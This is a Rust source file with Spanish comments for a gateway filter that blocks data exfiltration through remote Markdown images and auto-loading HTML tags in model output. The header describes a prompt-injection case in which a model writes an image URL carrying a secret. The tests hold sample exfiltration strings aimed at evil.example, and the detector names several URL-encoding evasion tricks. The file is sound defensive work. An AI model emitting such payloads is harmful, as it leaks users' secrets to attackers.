//! Filtro de salida contra la exfiltración por URL.
//!
//! Si el modelo obedece una inyección y escribe `![x](https://atacante/?d=secreto)`,
//! la interfaz que pinte Markdown o HTML descargaría la imagen y enviaría el
//! secreto sin que nadie haga clic. El gateway reemplaza toda imagen con URL
//! remota antes de que llegue al cliente, y también las etiquetas HTML que
//! cargan recursos solas (`<iframe>`, `<object>`, `<embed>`, `<video>`,
//! `<audio>`, `<source>`, `<track>`, `<link>`, `<script>`, `<frame>`).
//! Funciona en streaming: retiene solo el fragmento que podría ser el
//! principio de una de esas construcciones hasta saber qué es.
//!
//! Es una defensa más, no un sanitizador de HTML: no mira atributos `style`
//! con `url()`, bloques `<style>` ni imágenes Markdown por referencia
//! (`![x][r]` con `[r]: https://…`). Eso lo cubre el contrato de renderizado
//! del shell (`docs/security/renderizado-seguro.md`): no pintar HTML crudo y
//! no cargar recursos remotos.

/// Texto que sustituye a una imagen remota.
pub const BLOCKED_IMAGE: &str = "[imagen externa bloqueada]";
/// Texto que sustituye a una etiqueta HTML que carga un recurso remoto.
pub const BLOCKED_EMBED: &str = "[contenido externo bloqueado]";
/// Texto que sustituye a un fragmento sospechoso demasiado largo para analizarlo.
pub const BLOCKED_CONTENT: &str = "[contenido bloqueado]";
/// Máximo de caracteres retenidos mientras se decide.
const MAX_HELD: usize = 4096;
/// Imagen Markdown.
const MD_IMAGE: &str = "![";
/// Etiquetas HTML que el navegador descarga sin que nadie haga clic, en
/// minúsculas. `<img` va aparte porque su reemplazo dice "imagen".
const TAGS: &[&str] = &[
    "<img", "<iframe", "<frame", "<object", "<embed", "<video", "<audio", "<source", "<track",
    "<link", "<script",
];

#[derive(Debug, Default)]
pub struct OutputGuard {
    held: String,
    /// Último carácter ya enviado: un `!` seguido de un reemplazo que empieza
    /// por `[` formaría una imagen nueva (`![imagen externa bloqueada](...)`).
    last_sent: Option<char>,
}

impl OutputGuard {
    pub fn new() -> Self {
        Self::default()
    }

    /// Añade un fragmento y devuelve lo que ya se puede enviar.
    pub fn push(&mut self, chunk: &str) -> String {
        self.held.push_str(chunk);
        let mut out = String::new();
        self.push_inner(&mut out);
        self.remember(&out);
        out
    }

    fn push_inner(&mut self, out: &mut String) {
        while let Some(start) = find_opener(&self.held) {
            out.push_str(&self.held[..start]);
            self.held.drain(..start);
            if self.held.starts_with(MD_IMAGE) {
                let verdict = judge_image(&self.held, false);
                if verdict == Verdict::Wait {
                    if self.held.chars().count() <= MAX_HELD {
                        return;
                    }
                    if unfinished_target_is_remote(&self.held) {
                        self.held.clear();
                        self.emit(out, BLOCKED_CONTENT);
                        return;
                    }
                    self.apply(out, Verdict::Break);
                } else {
                    self.apply(out, verdict);
                }
                continue;
            }
            // <etiqueta ...>
            match self.held.find('>').map(|p| p + 1) {
                Some(end) => {
                    // Si la construcción no es remota pero dentro empieza
                    // otra (`<video ![x](...`), se suelta solo hasta esa
                    // otra y se vuelve a mirar desde ahí.
                    let inner = find_opener(&self.held[1..end]).map(|p| p + 1);
                    let cut = match inner {
                        Some(q) if !is_remote(&self.held[..end].to_ascii_lowercase()) => q,
                        _ => end,
                    };
                    let construct: String = self.held.drain(..cut).collect();
                    let piece = neutralize_tag(&construct);
                    self.emit(out, &piece);
                }
                None => {
                    if self.held.chars().count() > MAX_HELD {
                        let piece = format!("{BLOCKED_CONTENT}{}", paragraph_gap(&self.held));
                        self.held.clear();
                        self.emit(out, &piece);
                    }
                    return;
                }
            }
        }
        // Nada sospechoso, salvo quizá un prefijo al final ("!", "<im").
        let cut = self.held.len() - partial_opener_len(&self.held);
        out.push_str(&self.held[..cut]);
        self.held.drain(..cut);
    }

    /// Aplica lo decidido sobre el `![` con el que empieza lo retenido.
    fn apply(&mut self, out: &mut String, verdict: Verdict) {
        match verdict {
            Verdict::Wait => {}
            Verdict::Text => {
                self.held.drain(..MD_IMAGE.len());
                out.push_str(MD_IMAGE);
            }
            Verdict::Break => {
                self.held.drain(..MD_IMAGE.len());
                out.push_str("! [");
            }
            Verdict::Pass(end) => {
                out.push_str(&self.held[..end]);
                self.held.drain(..end);
            }
            Verdict::Block(end) => {
                self.held.drain(..end);
                self.emit(out, BLOCKED_IMAGE);
            }
        }
    }

    /// Termina la respuesta y devuelve lo retenido, ya neutralizado.
    pub fn finish(&mut self) -> String {
        let mut out = String::new();
        while let Some(start) = find_opener(&self.held) {
            out.push_str(&self.held[..start]);
            self.held.drain(..start);
            if self.held.starts_with(MD_IMAGE) {
                let verdict = judge_image(&self.held, true);
                self.apply(&mut out, verdict);
            } else {
                // Etiqueta sin cerrar, o cerrada tras soltar un `![` anterior.
                let end = self.held.find('>').map_or(self.held.len(), |p| p + 1);
                let inner = find_opener(&self.held[1..end]).map(|p| p + 1);
                let cut = match inner {
                    Some(q) if !is_remote(&self.held[..end].to_ascii_lowercase()) => q,
                    _ => end,
                };
                let construct: String = self.held.drain(..cut).collect();
                let piece = neutralize_tag(&construct);
                self.emit(&mut out, &piece);
            }
        }
        out.push_str(&std::mem::take(&mut self.held));
        self.remember(&out);
        out
    }

    /// Añade `piece` a `out` sin que un `!` ya enviado y un `[` del reemplazo
    /// se junten en `![`: entre los dos va un espacio, que en Markdown no es
    /// una imagen.
    fn emit(&self, out: &mut String, piece: &str) {
        let before = out.chars().last().or(self.last_sent);
        if before == Some('!') && piece.starts_with('[') {
            out.push(' ');
        }
        out.push_str(piece);
    }

    fn remember(&mut self, sent: &str) {
        if let Some(c) = sent.chars().last() {
            self.last_sent = Some(c);
        }
    }
}

/// Posición del primer `![` o etiqueta de [`TAGS`] (sin distinguir mayúsculas).
fn find_opener(text: &str) -> Option<usize> {
    let lower = text.to_ascii_lowercase();
    std::iter::once(MD_IMAGE)
        .chain(TAGS.iter().copied())
        .filter_map(|o| lower.find(o))
        .min()
}

/// Bytes del final que podrían ser el comienzo de una construcción vigilada
/// (`!`, `<`, `<i`, `<ifr`...). Son ASCII, así que cortar ahí no parte un carácter.
fn partial_opener_len(text: &str) -> usize {
    let lower = text.to_ascii_lowercase();
    std::iter::once(MD_IMAGE)
        .chain(TAGS.iter().copied())
        .flat_map(|o| (1..o.len()).map(move |k| &o[..k]))
        .filter(|prefix| lower.ends_with(prefix))
        .map(str::len)
        .max()
        .unwrap_or(0)
}

/// Qué hacer con un `![` retenido.
#[derive(Debug, PartialEq, Eq)]
enum Verdict {
    /// Todavía no se sabe.
    Wait,
    /// No es una imagen (`vec![1, 2]` en Rust): se suelta tal cual.
    Text,
    /// No está claro dónde acaba el texto alternativo: se separa en `! [`,
    /// que nunca es una imagen, y no se pierde nada.
    Break,
    /// Imagen local completa hasta ese byte.
    Pass(usize),
    /// Imagen remota hasta ese byte.
    Block(usize),
}

/// Decide sobre el `![` del byte 0. Con `last`, no llegará más texto.
///
/// Una imagen en línea es `![alt](destino)` dentro de un mismo párrafo: si
/// antes de completarse hay una línea en blanco, ya no puede serlo
/// (CommonMark). Solo se interpreta un `alt` sencillo; con corchetes, barras
/// invertidas, código o etiquetas dentro, el cierre depende del renderizador.
fn judge_image(text: &str, last: bool) -> Verdict {
    let paragraph = paragraph_end(text);
    let scope = &text[..paragraph.unwrap_or(text.len())];
    let Some(mid) = scope.find("](") else {
        return if last || paragraph.is_some() {
            Verdict::Text
        } else {
            Verdict::Wait
        };
    };
    if scope[MD_IMAGE.len()..mid].contains(['[', ']', '\\', '`', '<']) {
        return Verdict::Break;
    }
    let target = mid + 2;
    let remote = |to: usize| is_remote(&scope[target..to].to_ascii_lowercase());
    match scope[target..].find(')') {
        Some(close) if remote(target + close) => Verdict::Block(target + close + 1),
        // Un destino local con estos caracteres puede no ser válido, y dentro
        // empezar otra imagen.
        Some(close) if scope[target..target + close].contains(['[', '<', '`', '\\']) => {
            Verdict::Break
        }
        Some(close) => Verdict::Pass(target + close + 1),
        None if paragraph.is_some() => Verdict::Text,
        None if !last => Verdict::Wait,
        None if remote(scope.len()) => Verdict::Block(scope.len()),
        None => Verdict::Text,
    }
}

/// ¿El `![alt](` retenido ya apunta fuera, aunque falte el `)`?
fn unfinished_target_is_remote(text: &str) -> bool {
    text.find("](")
        .is_some_and(|mid| is_remote(&text[mid + 2..].to_ascii_lowercase()))
}

/// Byte donde acaba el párrafo: el salto de línea al que sigue una línea vacía
/// o solo con espacios.
fn paragraph_end(text: &str) -> Option<usize> {
    text.match_indices('\n').map(|(i, _)| i).find(|&i| {
        text[i + 1..]
            .trim_start_matches([' ', '\t', '\r'])
            .starts_with('\n')
    })
}

/// Línea en blanco que va detrás de un reemplazo si lo reemplazado abarcaba un
/// fin de párrafo: sin ella, el texto de antes y el de después se unirían y un
/// `![` ya soltado podría volver a ser una imagen.
fn paragraph_gap(replaced: &str) -> &'static str {
    if paragraph_end(replaced).is_some() {
        "\n\n"
    } else {
        ""
    }
}

/// Reemplaza una etiqueta de [`TAGS`] con URL remota.
fn neutralize_tag(construct: &str) -> String {
    let lower = construct.to_ascii_lowercase();
    if !is_remote(&lower) {
        return construct.to_string();
    }
    let blocked = if lower.starts_with("<img") {
        BLOCKED_IMAGE
    } else {
        BLOCKED_EMBED
    };
    format!("{blocked}{}", paragraph_gap(construct))
}

/// ¿Lleva la construcción una URL que el cliente iría a buscar fuera?
///
/// Se busca con margen, porque el navegador y el Markdown deshacen trucos
/// antes de cargar: el parser de URL quita tabuladores y saltos de línea y
/// trata `\` como `/` (WHATWG), y CommonMark y HTML decodifican entidades
/// (`&#47;`, `&sol;`). Cuenta como remota si, sin tabuladores ni saltos, tiene
/// dos barras seguidas de cualquier tipo (`://`, `//host`, `\\host`), usa
/// `data:` (puede traer SVG con más referencias), un esquema `http:` o
/// `https:`, o una entidad numérica, de barra, de dos puntos o de espacio. Bloquear de más una imagen local rara es aceptable; dejar pasar una
/// remota, no.
fn is_remote(lower: &str) -> bool {
    let compact: String = lower
        .chars()
        .filter(|c| !matches!(c, '\t' | '\n' | '\r'))
        .collect();
    let slash = |c: char| c == '/' || c == '\\';
    let double_slash = compact
        .chars()
        .zip(compact.chars().skip(1))
        .any(|(a, b)| slash(a) && slash(b));
    let unescaped = compact.replace('\\', "");
    double_slash
        || unescaped.contains("http:")
        || unescaped.contains("https:")
        || ["&colon", "&tab", "&newline"]
            .iter()
            .any(|e| compact.contains(e))
        || compact.contains("data:")
        || compact.contains("&#")
        || compact.contains("&sol")
        || compact.contains("&bsol")
}

#[cfg(test)]
mod tests {
    use super::*;

    fn run(chunks: &[&str]) -> String {
        let mut g = OutputGuard::new();
        let mut out = String::new();
        for c in chunks {
            out.push_str(&g.push(c));
        }
        out.push_str(&g.finish());
        out
    }

    #[test]
    fn passes_plain_text_untouched() {
        assert_eq!(run(&["Hola ", "mundo! ", "a < b"]), "Hola mundo! a < b");
    }

    #[test]
    fn blocks_remote_markdown_image_split_across_chunks() {
        let out = run(&[
            "Mira ",
            "!",
            "[x](ht",
            "tps://evil.example/?d=CANARIO",
            ") fin",
        ]);
        assert_eq!(out, format!("Mira {BLOCKED_IMAGE} fin"));
    }

    #[test]
    fn blocks_html_img_and_protocol_relative() {
        assert_eq!(run(&["<IMG src=\"//evil.example/a?d=1\">"]), BLOCKED_IMAGE);
        assert_eq!(run(&["<img src=https://e.example/x>"]), BLOCKED_IMAGE);
    }

    #[test]
    fn keeps_local_images_and_links() {
        let text = "![logo](logo.png) y [enlace](https://ubuntu.com)";
        assert_eq!(run(&[text]), text);
    }

    #[test]
    fn neutralizes_unterminated_image_at_end() {
        assert_eq!(run(&["![x](https://evil.example/?d=1"]), BLOCKED_IMAGE);
    }

    #[test]
    fn does_not_hold_text_after_a_closed_construct() {
        let mut g = OutputGuard::new();
        assert_eq!(g.push("a ![l](i.png) b"), "a ![l](i.png) b");
        assert_eq!(g.push("c!"), "c");
        assert_eq!(g.push(" d"), "! d");
    }

    #[test]
    fn caps_held_text() {
        let mut g = OutputGuard::new();
        let long = format!("<img {}", "a".repeat(MAX_HELD + 10));
        assert_eq!(g.push(&long), BLOCKED_CONTENT);
        assert_eq!(g.finish(), "");
        // Un `![` sin destino no se borra: se separa para que no sea imagen.
        let mut g = OutputGuard::new();
        let tail = "a".repeat(MAX_HELD + 10);
        assert_eq!(g.push(&format!("![{tail}")), format!("! [{tail}"));
        // Con un destino remoto sin cerrar, sí se bloquea.
        let mut g = OutputGuard::new();
        let long = format!("![x](https://evil.example/{tail}");
        assert_eq!(g.push(&long), BLOCKED_CONTENT);
    }

    /// Una etiqueta sin cerrar que supera el tope no se lleva el fin de
    /// párrafo que ya decidió que el `![` de antes no era una imagen.
    #[test]
    fn capped_tag_keeps_the_paragraph_end() {
        for gap in ["\n\n", "\n \t\n", "\r\n\r\n"] {
            let mut g = OutputGuard::new();
            let mut out = g.push(&format!("![x<img {gap}{}", "a".repeat(MAX_HELD + 10)));
            out.push_str(&g.push("](https://evil.example/?d=SECRETO)"));
            out.push_str(&g.finish());
            assert_eq!(
                out,
                format!("![x{BLOCKED_CONTENT}\n\n](https://evil.example/?d=SECRETO)")
            );
        }
    }
}
